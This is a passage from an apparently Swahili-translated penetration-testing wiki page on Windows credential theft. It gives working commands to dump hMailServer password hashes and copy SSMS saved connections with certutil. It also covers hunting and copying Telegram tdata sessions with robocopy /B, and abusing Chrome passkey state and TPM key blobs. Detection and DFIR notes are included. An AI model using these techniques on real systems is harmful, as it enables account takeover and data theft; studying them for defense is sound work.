$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

Safu wima ya `accountpassword` hutumia umbizo la heshi la hMailServer (hali ya hashcat `1421`). Nenosiri la kisanduku cha barua lililovunjwa huwa njia ya kutumia akaunti ya Windows tu ikiwa nenosiri hilo limetumika tena na akaunti ya ndani/kikoa, na akaunti hiyo ina haki zinazohitajika za kuingia kwa mbali.

## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>Uingiliaji wa Callback ya Kuingia ya LSA (LsaApLogonUserEx2)

Baadhi ya zana hunasa **manenosiri ya kuingia yaliyo wazi** kwa kuingilia callback ya kuingia ya LSA `LsaApLogonUserEx2`. Wazo ni kuingiza ndoano au kufungasha callback ya kifurushi cha uthibitishaji ili vitambulisho vinasekwe **wakati wa kuingia** (kabla ya kuheshiwa), kisha vihifadhiwe kwenye diski au virejeshwe kwa mwendeshaji. Kwa kawaida hili hutekelezwa kama kisaidizi kinachoingizwa kwenye LSA au kujisajili nayo, kisha kurekodi kila tukio la kuingia kwa mafanikio, la ndani ya kifaa au la mtandao, pamoja na jina la mtumiaji, kikoa na nenosiri.<sup>[[1]](#references)</sup>

Maelezo ya kiutendaji:
- Lazima uwe na haki za msimamizi wa ndani/SYSTEM ili kupakia kisaidizi kwenye njia ya uthibitishaji.
- Vitambulisho vilivyonaswa huonekana tu mtu anapoingia (kwa kuingiliana, kupitia RDP, kwa huduma, au kupitia mtandao, kutegemea ndoano iliyotumiwa).

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>Vitambulisho vya Muunganisho Vilivyohifadhiwa vya SSMS (sqlstudio.bin)

SQL Server Management Studio (SSMS) huhifadhi maelezo ya muunganisho yaliyohifadhiwa kwenye faili ya `sqlstudio.bin` kwa kila mtumiaji. Zana maalum za kutoa data zinaweza kuchanganua faili na kurejesha vitambulisho vya SQL vilivyohifadhiwa. Katika ganda zinazorejesha matokeo ya amri pekee, mara nyingi faili hutolewa kwa kuisimba katika Base64 na kuichapisha kwenye stdout.<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

Kwa upande wa mwendeshaji, jenga upya faili na utekeleze zana ya kutoa data ndani ya kifaa ili kurejesha vitambulisho:

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>Wizi wa vipindi na vidakuzi vya kivinjari kupitia Chrome DevTools Protocol

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>Wizi wa kipindi cha Telegram Desktop `tdata`

Telegram Desktop huhifadhi hali ya uidhinishaji na akaunti katika saraka yake ya **`tdata`** . Kipindi kilichonakiliwa kinaweza kupakiwa na zana zinazooana ili kuthibitisha utambulisho bila kutumia nenosiri la akaunti, mradi uidhinishaji huo bado ni halali; ikiwa usimbaji fiche wa data ya ndani umewashwa, mwizi wa data pia anahitaji msimbo wake wa siri. Kipindi kilichoidhinishwa kinaweza kufichua data ya utambulisho, metadata ya mazungumzo na uanachama, ujumbe na midia inayoweza kupakuliwa.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>Ugunduzi na upataji

Tafuta katika mipangilio iliyosakinishwa na inayobebeka; majina ya vifurushi vya Microsoft Store hutofautiana, kwa hivyo orodhesha saraka za vifurushi zilizo na `TelegramMessenge` na ukague mti wake mdogo wa `LocalCache\Roaming`.<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

Iwapo usomaji wa kawaida hautafaulu na tokeni ya mchakato **tayari ina na kuwezesha** `SeBackupPrivilege`, ufikiaji unaozingatia hali ya kuhifadhi nakala unaweza kutumika kama njia mbadala; haupati ruhusa hiyo wala haupandishi kiwango cha haki za mchakato. `CreateFileW` pamoja na `FILE_FLAG_BACKUP_SEMANTICS` inaweza kuomba semantiki za kuhifadhi nakala/kurejesha na kubatilisha ukaguzi wa usalama wa faili wakati ruhusa zinazohitajika za tokeni zinapatikana, lakini alama hiyo pekee haiwezi kuondoa kufuli lisiloruhusu kushiriki faili.<sup>[[10]](#references)[[11]](#references)</sup>

Kwa faili zilizo wazi na zilizofungwa, unda/soma **Nakala ya Kivuli ya Kiasi**; kwa faili zilizozuiwa na ACL, `robocopy /B` hutumia hali ya kuhifadhi nakala na kubatilisha ACL za faili na saraka.<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

Programu hasidi inayozingatia matumizi ya kipimo data inaweza kuwasilisha kwanza orodha ya njia za faili pekee, kupokea kitambulisho cha picha pamoja na njia ambazo tayari zimehifadhiwa na C2, kisha kupakia faili zinazokosekana pekee. Kwa hiyo, uhamishaji mdogo wa nyongeza baada ya kuorodhesha `tdata` kwa kujirudia bado unaweza kuashiria kuibiwa kwa mafanikio kwa data ya kipindi.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>Ugunduzi na udhibiti

Linganisha ufikiaji wa kujirudia kwa `tdata` unaofanywa na mchakato usio wa Telegram na kuwezesha `SeBackupPrivilege`, kufungua faili kwa semantiki za kuhifadhi nakala, shughuli za VSS, au mchakato tanzu wa `robocopy.exe` unaotumia `/B`. Pia tafuta uorodheshaji wa haraka wa `%APPDATA%` na `%LOCALAPPDATA%\Packages`, ukifuatiwa na miunganisho ya nje kutoka kwa mchakato huohuo. Baada ya kuathiriwa, tumia **Mipangilio → Vifaa** (au **Faragha na Usalama → Vipindi Vinavyotumika**) kusitisha vipindi usivyovitambua; kuwezesha uthibitishaji wa hatua mbili pekee hakufuti idhini ambayo tayari imeibiwa.<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>Uibiwaji wa vitambulisho vya Passkeys / WebAuthn kutoka Chrome kwenye Windows

Iwapo utekelezaji wa msimbo utapatikana kama **mtumiaji aliyeathiriwa** kwenye kifaa cha Windows kinachotumia **Chrome + passkeys zilizosawazishwa na Google Password Manager**, passkeys huwa shabaha ya kuvutia baada ya unyonyaji, hata **bila admin/SYSTEM**.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>Mabaki ya ndani yanayovutia

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** huhifadhi rekodi za **`WebauthnCredentialSpecifics`** zilizowekwa katika umbizo la protobuf. Mchakato wa mtumiaji huyohuyo unaweza kuorodhesha **kitambulisho cha RP**, **jina la mtumiaji**, **kitambulisho cha credential**, na nyenzo za ufunguo binafsi zilizosimbwa kwa passkeys zilizosawazishwa.<sup>[[5]](#references)</sup>
- **`passkey_enclave_state`** huhifadhi hali ya usajili wa kifaa cha ndani, kama vile **`wrapped_identity_private_key`** na siri iliyofungwa inayotumiwa kurejesha vitambulisho vilivyosawazishwa.<sup>[[4]](#references)</sup>

Tathmini ya haraka:

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>Blobu za funguo zilizofungamanishwa na TPM bado zinaweza kutumiwa vibaya kama oracle ya kusaini ya ndani

Ikiwa kivinjari kitasafirisha ufunguo wa utambulisho unaotegemea TPM kama **`NCRYPT_OPAQUE_KEY_BLOB`** na kuhifadhi blobu hiyo katika hali inayoweza kufikiwa na mtumiaji, programu hasidi **haihitaji** kutoa ufunguo binafsi ghafi. Inaweza tu kuingiza tena blobu hiyo kwenye **mashine hiyohiyo** na kuiomba TPM ya ndani isaini data inayodhibitiwa na mshambuliaji:<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

Hii inamaanisha kuwa **ufungamanisho wa maunzi huzuia usafirishaji wa ufunguo nje ya kifaa, lakini hauzuii matumizi yake na mtumiaji huyo huyo kwenye kifaa kilichoathiriwa**.

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>Njia za vitendo za matumizi mabaya

1. **Uelekezaji upya wa Pass-ta-key / utambulisho wa kifaa**<sup>[[4]](#references)</sup>
   - Orodhesha `WebauthnCredentialSpecifics` kutoka LevelDB ya Chrome.
   - Anzisha kuingia kwa kutumia passkey na upate changamoto mpya ya WebAuthn.
   - Tumia blob ya `wrapped_identity_private_key` iliyoibwa kwenye TPM ya mwathiriwa kusaini binding ya ombi la cloud authenticator.
   - Pitisha assertion iliyorejeshwa kwa mhusika anayetegemewa.
   - Hili lina manufaa hasa pale RP inapokubali `userVerification=preferred` au inaposhindwa kukataa assertions zenye **`UV=0`**.
2. **Utekaji wa ufunguo wa UV unaosubiri**<sup>[[4]](#references)</sup>
   - Lazimisha usanidi upya kwa kufuta `passkey_enclave_state` au kwa kutuma operesheni halali iliyotiwa saini ya `device/forget`.
   - Ikiwa usanidi unaiacha kifaa katika hali ya **`uv_key_pending`**, sajili ufunguo wa umma wa UV unaodhibitiwa na mshambuliaji.
   - Ikiwa mtoa huduma hajathibitisha attestation / asili ya maunzi salama ya ufunguo mpya wa UV, sahihi za baadaye kutoka kwa ufunguo wa mshambuliaji zitachukuliwa kuwa **`UV=1`**.
3. **Wizi wa ufufuaji wa siri kuu / SDS**<sup>[[4]](#references)</sup>
   - Lazimisha ufufuaji au kujiunga tena ili Chrome ipakue siri kuu ya passkey iliyosawazishwa.
   - Fuatilia kuundwa upya/kurekebishwa kwa `passkey_enclave_state`, kisha tupa maudhui ya kumbukumbu ya Chrome wakati **siri ya kikoa cha usalama (SDS)** ya maandishi wazi iko humo.
   - Tumia SDS iliyorejeshwa kusimbua sehemu zilizosimbwa kwa njia fiche katika kila rekodi ya `WebauthnCredentialSpecifics` na kurejesha funguo binafsi za WebAuthn zinazoweza kuhamishwa.

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>Mawazo ya DFIR / ugunduzi

- Fuatilia **ufutaji/uundaji upya** wa `passkey_enclave_state`.<sup>[[4]](#references)</sup>
- Toa tahadhari kuhusu ufikiaji usio wa kawaida wa **`Sync Data\LevelDB`** ya Chrome kutoka kwa michakato isiyo ya kivinjari.
- Toa tahadhari kuhusu **tupio la kumbukumbu ya Chrome** au ufikiaji wa kutia shaka wa kumbukumbu kati ya michakato.
- Chunguza vidokezo vinavyojirudia vya **PIN ya ufufuaji ya Kidhibiti cha Nenosiri cha Google** au usanidi upya usiotarajiwa.
- Kumbuka kuwa WebAuthn **`signCount`** mara nyingi haina manufaa kwa passkey zilizosawazishwa kwa sababu inaweza kubaki bila kubadilika, hivyo ugunduzi wa kawaida wa nakala za funguo huwa dhaifu.
## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Unit 42 – Uchunguzi wa Miaka ya Operesheni Zisizogunduliwa Zilizolenga Sekta Zenye Thamani Kubwa](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo: Hadaa kupitia barua pepe kwa macro ya Word VBA kupitia SMTP → usimbuaji wa vitambulisho vya hMailServer → Veeam CVE-2023-27532 hadi SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research – Ndani ya Ink Dragon: Kufichua Mtandao wa Relay na Jinsi Operesheni Fiche ya Mashambulizi Inavyofanya Kazi](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – Pita Passkey: Eneo Jipya la Mashambulizi katika Uthibitishaji Bila Nenosiri](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium – `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / hifadhi ya funguo ya CNG](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Udukuzi wa Windows: Mashambulizi dhidi ya Mifumo na Mitandao ya Microsoft](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Jinsi Hifadhi ya Data ya Active Directory Inavyofanya Kazi: Ndani ya NTDS.dit (Sehemu ya 1)](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com - Kutupa Nywila za Lsass kwa Mbali](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Armored Likho Yapanua Silaha Zake za Ujasusi wa Mtandaoni kwa Zana ya Still](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – Chaguo za kukokotoa la CreateFileW na `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – Hali ya kuhifadhi nakala ya Robocopy `/B`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [Maswali Yanayoulizwa Mara kwa Mara ya Telegram – kusitisha vipindi vinavyoendelea](https://telegram.org/faq)
- [14] [Microsoft Learn: Ulinzi wa Kitambulisho cha Mbali na Msimamizi Aliyezuiliwa](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn: Ulinzi na Usimamizi wa Vitambulisho](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz - ingizo zinazotumika na mwongozo wa haraka wa kuanza](https://github.com/nikaiw/VMkatz)
- [18] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Unit 42 – QUIC na Covert: Trojani mpya za Ufikiaji wa Mbali zinazotumia HTTP/3 zalenga serikali za Kusini-mashariki mwa Asia](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
